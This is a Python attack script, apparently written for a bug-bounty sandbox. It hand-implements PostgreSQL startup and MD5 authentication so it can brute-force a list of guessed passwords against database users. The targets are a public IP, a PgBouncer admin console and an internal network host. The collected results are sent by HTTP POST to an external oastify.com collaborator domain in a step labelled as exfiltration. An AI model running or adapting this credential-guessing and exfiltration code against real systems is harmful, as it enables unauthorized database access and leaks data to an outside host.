import socket, struct, ssl, hashlib, json, urllib.request

COLLAB = "u0vcshcdudovdyw0kla562fy3p9hxjgogw10es4k09.oastify.com"
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def recv_msg(ss):
    hdr = ss.recv(5)
    if len(hdr) < 5:
        return None, b""
    typ = hdr[0:1]
    ln = struct.unpack("!i", hdr[1:5])[0]
    data = b""
    while len(data) < ln - 4:
        c = ss.recv(ln - 4 - len(data))
        if not c:
            break
        data += c
    return typ, data

def try_pw(host, port, user, db, pw, timeout=6):
    ss = None
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.sendall(struct.pack("!ii", 8, 80877103))
        if s.recv(1) != b"S":
            return "no-SSL"
        ss = ctx.wrap_socket(s, server_hostname="falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com")
        body = b"user\x00" + user.encode() + b"\x00database\x00" + db.encode() + b"\x00\x00"
        ss.sendall(struct.pack("!ii", len(body) + 8, 196608) + body)
        typ, data = recv_msg(ss)
        if typ != b"R":
            return "startup:" + str(typ) + ":" + data[:60].decode(errors="replace")
        code = struct.unpack("!i", data[:4])[0]
        if code != 5:
            return "auth-code-" + str(code)
        salt = data[4:8]
        h1 = hashlib.md5((pw + user).encode()).hexdigest()
        resp = "md5" + hashlib.md5(h1.encode() + salt).hexdigest()
        ss.sendall(b"p" + struct.pack("!i", len(resp) + 5) + resp.encode() + b"\x00")
        typ2, d2 = recv_msg(ss)
        if typ2 == b"R":
            return "OK-CODE" + str(struct.unpack("!i", d2[:4])[0])
        return "after-pw:" + str(typ2) + ":" + d2[:70].decode(errors="replace")
    except Exception as e:
        return "ERR:" + type(e).__name__ + ":" + str(e)[:40]
    finally:
        if ss:
            try:
                ss.close()
            except Exception:
                pass

PWS = ["", "avnadmin", "pgbouncer", "password", "aiven", "falcon", "sandbox", "default",
       "avnadmin123", "pgbouncer123", "postgres", "root", "falcon123", "ctf", "bugcrowd",
       "_aiven_managed", "_aiven_auditing", "managed", "auditing", "aiven123", "falcon2024",
       "falcon2025", "falcon2026", "sandbox123", "defaultdb", "avnadmin2024", "avnadmin2025",
       "avnadmin2026", "pgbouncer2024", "pgbouncer2025", "pgbouncer2026", "aiven2024",
       "aiven2025", "aiven2026", "password123", "123456", "admin", "admin123", "test",
       "test123", "changeme", "secret", "letmein", "qwerty", "falcon-bug-bounty",
       "dev-sandbox", "devsandbox", "dev_sandbox", "falcon-bug-bounty-flag",
       "falcon2023", "aiven2023",
       "pgbouncer2023", "avnadmin2023", "falcon", "ctf2026", "bugcrowd2026", "sandbox2026"]

def run_probe():
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/start", data=b"probe-start", method="POST"), timeout=10)
    except Exception:
        pass
    res = {}
    # target PG direct 12692
    for user in ["avnadmin", "_aiven_managed", "_aiven_auditing", "_rewind", "pgbouncer"]:
        hits = []
        for pw in PWS:
            r = try_pw("150.136.40.203", 12692, user, "defaultdb", pw)
            if r.startswith("OK"):
                hits.append([pw, r])
        res["target_12692_" + user] = hits
    # target PgBouncer 12691 admin console
    hits = []
    for pw in PWS:
        r = try_pw("150.136.40.203", 12691, "pgbouncer", "pgbouncer", pw)
        if r.startswith("OK"):
            hits.append([pw, r])
    res["target_12691_pgbouncer"] = hits
    # mesh PG host found earlier
    for user in ["avnadmin", "postgres", "pgbouncer"]:
        hits = []
        for pw in PWS:
            r = try_pw("10.132.1.94", 20294, user, "defaultdb", pw)
            if r.startswith("OK"):
                hits.append([pw, r])
        res["mesh_10.132.1.94_20294_" + user] = hits
    txt = json.dumps(res, default=str)
    try:
        urllib.request.urlopen(urllib.request.Request(
            "http://" + COLLAB + "/probe", data=txt.encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=10)
    except Exception as e:
        print("EXFIL-ERR", str(e)[:100], flush=True)
    print("PROBE-BEGIN len=%d" % len(txt), flush=True)
    for i in range(0, len(txt), 600):
        print("PROBE[%d] %s" % (i, txt[i:i+600]))
    print("PROBE-END", flush=True)
